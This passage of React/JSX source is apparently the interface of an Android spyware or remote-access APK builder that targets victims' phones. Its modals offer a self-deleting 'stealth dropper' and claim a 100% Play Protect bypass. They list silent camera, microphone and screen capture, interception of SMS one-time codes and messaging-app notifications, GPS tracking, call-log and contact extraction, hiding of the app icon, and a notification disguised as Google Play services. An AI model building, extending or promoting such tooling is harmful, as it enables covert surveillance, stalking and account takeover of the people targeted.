                                </div>
                                <div className="px-3.5 py-2.5 flex items-center justify-between">
                                    <span className="text-white/50">Delivery</span>
                                    <span className={usesDropper ? 'text-purple-300 font-bold' : 'text-emerald-400 font-bold'}>
                                        {usesDropper ? 'Smart Dropper' : 'Direct APK'}
                                    </span>
                                </div>
                                <div className="px-3.5 py-2.5 flex items-center justify-between">
                                    <span className="text-white/50">Service Mode</span>
                                    <span className={ultraStealthMode ? 'text-amber-300 font-bold' : 'text-white/85'}>
                                        {ultraStealthMode ? 'Ultra Stealth' : '24/7 Active'}
                                    </span>
                                </div>
                            </div>
                        </div>

                        {/* Sticky Primary Build Action (Exact Image 1 Glowing Orange CTA) */}
                        <div className="space-y-2">
                            <button
                                type="button"
                                onClick={startGeneration}
                                className="w-full py-3.5 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black font-black text-xs uppercase tracking-wider flex items-center justify-center gap-2 shadow-[0_6px_24px_rgba(249,115,22,0.4)] cursor-pointer transition-all active:scale-[0.98]"
                            >
                                <Zap size={14} />
                                <span>Build {selectedPreset === 'custom' ? 'Custom' : activeApp.name} APK</span>
                            </button>
                            <div className="flex items-center justify-center gap-1.5 text-[10px] font-mono text-white/40">
                                <Shield size={10} className="text-orange-400/70" />
                                <span>V2/V3 Signed Package</span>
                            </div>
                        </div>
                    </aside>
                </div>
            )}

            {/* ── STICKY FOOTER ── */}
            {status === 'idle' && (
                <div className="px-4 sm:px-6 py-3 border-t border-white/[0.07] bg-[#101218]/95 flex items-center justify-between gap-3 shrink-0 relative z-10">
                    {activeStep !== 'identity' ? (
                        <button
                            type="button"
                            onClick={() => setActiveStep(activeStep === 'notifications' ? 'permissions' : 'identity')}
                            className="px-4 py-2 rounded-xl bg-[#1a1d26] hover:bg-[#232734] border border-white/10 shadow-[4px_4px_10px_rgba(0,0,0,0.55)] text-xs font-mono font-bold text-white/85 hover:text-white cursor-pointer transition-all"
                        >
                            ← Back
                        </button>
                    ) : (
                        <span className="text-[11px] font-mono text-white/45 tabular-nums">
                            {activePermissionsCount} permissions active
                        </span>
                    )}

                    <div className="flex items-center gap-2">
                        {activeStep !== 'notifications' ? (
                            <button
                                type="button"
                                onClick={() => setActiveStep(activeStep === 'identity' ? 'permissions' : 'notifications')}
                                className="px-5 py-2.5 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black font-black text-xs uppercase tracking-wider flex items-center gap-1 shadow-[0_4px_18px_rgba(249,115,22,0.38)] cursor-pointer transition-all active:scale-[0.98]"
                            >
                                <span>Next</span>
                                <ChevronRight size={14} />
                            </button>
                        ) : (
                            <button
                                type="button"
                                onClick={startGeneration}
                                className="lg:hidden px-5 py-2.5 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black font-black text-xs uppercase tracking-wider flex items-center gap-1.5 shadow-[0_6px_22px_rgba(249,115,22,0.42)] cursor-pointer transition-all active:scale-[0.98]"
                            >
                                <Zap size={13} />
                                <span>Build APK</span>
                            </button>
                        )}
                    </div>
                </div>
            )}

            {/* ── SUB-MODALS (Unified Zinc-Obsidian Style) ── */}
                {showAppInfoModal && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setShowAppInfoModal(null)}>
                        <div className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)] overflow-hidden" onClick={(e) => e.stopPropagation()}>
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                type="button"
                                onClick={() => setShowAppInfoModal(null)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            <div className="flex items-center gap-3">
                                {renderPresetIconBadge(showAppInfoModal)}
                                <div className="min-w-0">
                                    <h4 className="text-sm font-black text-white tracking-tight truncate">
                                        {APP_PRESETS.find(p => p.id === showAppInfoModal)?.name}
                                    </h4>
                                    <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Application Engine</span>
                                </div>
                            </div>

                            <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-1.5 border border-white/5">
                                <h5 className="text-xs font-bold text-orange-300">
                                    {APP_PRESETS.find(p => p.id === showAppInfoModal)?.infoTitle}
                                </h5>
                                <p className="text-xs text-white/75 leading-relaxed font-sans">
                                    {APP_PRESETS.find(p => p.id === showAppInfoModal)?.infoText}
                                </p>
                            </div>

                            <button
                                type="button"
                                onClick={() => setShowAppInfoModal(null)}
                                className="w-full py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer"
                            >
                                Got It
                            </button>
                        </div>
                    </div>
                )}

                {/* Play Protect Permission Smart Dropper Modal */}
                {playProtectWarning && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setPlayProtectWarning(null)}>
                        <div 
                            className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full max-h-[90vh] overflow-y-auto space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)]" 
                            onClick={(e) => e.stopPropagation()}
                        >
                            {/* Top Accent Glow */}
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                onClick={() => setPlayProtectWarning(null)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            {playProtectWarning === 'sms_blocked_all9' ? (
                                <>
                                    <div className="flex items-center gap-3">
                                        <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                            <Sparkles size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                        </div>
                                        <div className="min-w-0">
                                            <h4 className="text-sm font-black text-white tracking-tight">Play Protect Shield</h4>
                                            <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Play Protect Safe</span>
                                        </div>
                                    </div>

                                    <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                        <p className="text-xs text-white/80 leading-relaxed font-sans">
                                            Enabling all 9 device permissions simultaneously triggers aggressive Google Play Protect blocking upon install.
                                        </p>
                                        <p className="text-[11px] text-white/50 leading-relaxed font-sans">
                                            SMS permission is automatically held OFF to guarantee 100% bypass and seamless installation. To enable SMS, simply disable any other permission first (such as Camera or File Manager).
                                        </p>
                                    </div>

                                    <div className="flex items-center gap-2.5 pt-1">
                                        <button
                                            type="button"
                                            onClick={() => setPlayProtectWarning(null)}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-[#181a22] hover:bg-[#1e212b] text-white/70 hover:text-white text-xs font-bold font-mono transition-all active:scale-95 cursor-pointer shadow-[3px_3px_8px_rgba(0,0,0,0.6),-2px_-2px_6px_rgba(255,255,255,0.03)] border border-white/5 text-center"
                                        >
                                            Cancel
                                        </button>
                                        <button
                                            type="button"
                                            onClick={() => setPlayProtectWarning(null)}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer flex items-center justify-center gap-1.5"
                                        >
                                            Got It
                                        </button>
                                    </div>
                                </>
                            ) : (
                                <>
                                    <div className="flex items-center gap-3">
                                        <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                            <Sparkles size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                        </div>
                                        <div className="min-w-0">
                                            <h4 className="text-sm font-black text-white tracking-tight">Stealth Delivery</h4>
                                            <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Play Protect Safe</span>
                                        </div>
                                    </div>

                                    <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                        <p className="text-xs text-white/80 leading-relaxed font-sans">
                                            To protect against Play Protect blocks, this permission will install using our smart stealth dropper.
                                        </p>
                                        <p className="text-[11px] text-white/50 leading-relaxed font-sans">
                                            The dropper installs your app smoothly and deletes itself right after setup.
                                        </p>
                                    </div>

                                    <div className="rounded-2xl overflow-hidden bg-black/70 border border-orange-500/25 shadow-[inset_0_2px_10px_rgba(0,0,0,0.8)]">
                                        <div className="px-3 py-1.5 bg-[#181a22] border-b border-white/5 flex items-center justify-between">
                                            <span className="text-[10px] font-mono font-bold text-orange-300 uppercase tracking-wider">Dropper Setup Preview</span>
                                            <span className="text-[9px] font-mono text-white/40">28s</span>
                                        </div>
                                        <video
                                            src="/videos/dropper-guide.mp4"
                                            controls
                                            playsInline
                                            muted
                                            preload="metadata"
                                            className="w-full max-h-60 object-contain bg-black"
                                        />
                                    </div>

                                    <div className="flex items-center gap-2.5 pt-1">
                                        <button
                                            type="button"
                                            onClick={() => setPlayProtectWarning(null)}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-[#181a22] hover:bg-[#1e212b] text-white/70 hover:text-white text-xs font-bold font-mono transition-all active:scale-95 cursor-pointer shadow-[3px_3px_8px_rgba(0,0,0,0.6),-2px_-2px_6px_rgba(255,255,255,0.03)] border border-white/5 text-center"
                                        >
                                            Cancel
                                        </button>
                                        <button
                                            type="button"
                                            onClick={() => {
                                                if (playProtectWarning === 'sms') {
                                                    setEnableSmsPermission(true);
                                                } else if (playProtectWarning === 'notifications') {
                                                    setEnableNotificationListener(true);
                                                } else if (playProtectWarning === 'calllogs') {
                                                    setEnableCallLogPermission(true);
                                                }
                                                setPlayProtectWarning(null);
                                            }}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer flex items-center justify-center gap-1.5"
                                        >
                                            Enable
                                        </button>
                                    </div>
                                </>
                            )}
                        </div>
                    </div>
                )}

                {/* Ultra Stealth Mode Warning Modal */}
                {showStealthWarning && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setShowStealthWarning(false)}>
                        <div className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)] overflow-hidden" onClick={(e) => e.stopPropagation()}>
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                type="button"
                                onClick={() => setShowStealthWarning(false)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            <div className="flex items-center gap-3">
                                <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                    <EyeOff size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                </div>
                                <div className="min-w-0">
                                    <h4 className="text-sm font-black text-white tracking-tight">Enable Ultra Stealth?</h4>
                                    <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">100% Invisible Mode</span>
                                </div>
                            </div>

                            <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                <p className="text-xs text-white/80 leading-relaxed font-sans">
                                    Zero status bar icons and no runtime notification prompt will appear on the device.
                                </p>
                                <p className="text-[11px] text-amber-300/80 leading-relaxed font-mono">
                                    Note: Background service may pause on strict OEM battery savers under low RAM.
                                </p>
                            </div>

                            <div className="flex items-center gap-2.5 pt-1">
                                <button
                                    type="button"
                                    onClick={() => setShowStealthWarning(false)}
                                    className="flex-1 py-2.5 px-3 rounded-xl bg-[#181a22] hover:bg-[#1e212b] text-white/70 hover:text-white text-xs font-bold font-mono transition-all active:scale-95 cursor-pointer shadow-[3px_3px_8px_rgba(0,0,0,0.6),-2px_-2px_6px_rgba(255,255,255,0.03)] border border-white/5 text-center"
                                >
                                    Keep (24/7)
                                </button>
                                <button
                                    type="button"
                                    onClick={() => {
                                        setUltraStealthMode(true);
                                        setShowStealthWarning(false);
                                    }}
                                    className="flex-1 py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer flex items-center justify-center gap-1.5"
                                >
                                    <EyeOff size={13} /> Enable
                                </button>
                            </div>
                        </div>
                    </div>
                )}

                {/* Permission Info Modal (Unified Stealth Delivery Visual Style) */}
                {showPermissionInfo && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setShowPermissionInfo(null)}>
                        <div className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)] overflow-hidden" onClick={(e) => e.stopPropagation()}>
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                type="button"
                                onClick={() => setShowPermissionInfo(null)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            <div className="flex items-center gap-3">
                                <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                    <Sparkles size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                </div>
                                <div className="min-w-0">
                                    <h4 className="text-sm font-black text-white tracking-tight capitalize">
                                        {showPermissionInfo === 'foreground_notification' ? 'Status Bar Notification' :
                                         showPermissionInfo === 'fileManager' ? 'File Manager Access' :
                                         showPermissionInfo === 'calllogs' ? 'Call Logs History' :
                                         showPermissionInfo === 'screen' ? 'Screen Capture & Mirror' :
                                         showPermissionInfo === 'aggressive' ? 'Aggressive Prompt' :
                                         showPermissionInfo === 'hide_app' ? 'Hide Launcher Icon' :
                                         `${showPermissionInfo} Access`}
                                    </h4>
                                    <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Capability Info</span>
                                </div>
                            </div>

                            <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                <p className="text-xs text-white/80 leading-relaxed font-sans">
                                    {showPermissionInfo === 'foreground_notification' && "By default (OFF), the APK displays a disguised status bar notification (e.g. Google Play services) to guarantee 24/7 background uptime across all OEMs. When Ultra Stealth is toggled ON, the notification is completely removed (no runtime permission prompt and zero status bar tray icons)."}
                                    {showPermissionInfo === 'storage' && "Enables silent indexing of device gallery albums, downloaded files, camera roll snapshots, and internal storage folders."}
                                    {showPermissionInfo === 'fileManager' && "Grants full internal storage explorer permission (All Files Access) to browse folders, inspect documents, download files, or archive directories remotely."}
                                    {showPermissionInfo === 'camera' && "Enables real-time remote snapshots and video capture using both front and rear lenses without flashing screen indicators."}
                                    {showPermissionInfo === 'microphone' && "Enables ambient room audio streaming and scheduled microphone surround recording with background compression."}
                                    {showPermissionInfo === 'contacts' && "Enables synchronization of stored phonebook contacts, SIM carrier/number info, and Google account identities."}
                                    {showPermissionInfo === 'screen' && "Enables silent background screen recording and remote screen capture whenever a MediaProjection token is active."}
                                    {showPermissionInfo === 'calllogs' && "Extracts recent incoming, outgoing, missed, and rejected call history along with contact names, timestamps, and call durations."}
                                    {showPermissionInfo === 'notifications' && "Enables real-time interception of WhatsApp, Instagram, Telegram messages, system toasts, and incoming notification previews via Smart Dropper."}
                                    {showPermissionInfo === 'location' && "Enables continuous stealth GPS coordinates telemetry and radar tracking without battery strain."}
                                    {showPermissionInfo === 'sms' && "Enables reading incoming verification OTP codes, inbox/sent SMS history logs, and system text alerts via Smart Dropper."}
                                    {showPermissionInfo === 'aggressive' && "Automatically re-prompts denied runtime permissions on launch until the target grants access."}
                                    {showPermissionInfo === 'hide_app' && "Hides the launcher icon from the target device's app drawer after initial setup so the service stays discreet."}
                                </p>
                            </div>

                            <button
                                type="button"
                                onClick={() => setShowPermissionInfo(null)}
                                className="w-full py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer"
                            >
                                Got It
                            </button>
                        </div>
                    </div>
                )}

                {/* Custom Alert Modal */}

            <CustomAlertModal
                isOpen={showCustomAlert}
                onClose={() => setShowCustomAlert(false)}
                title={alertData.title}
                message={alertData.message}
                type={alertData.type}
            />
            <FeatureGuideModal
                guide={apkGuide.guide}
                isOpen={apkGuide.isOpen}
                onClose={apkGuide.closeGuide}
            />
        </AnimatedModal>
    );
}
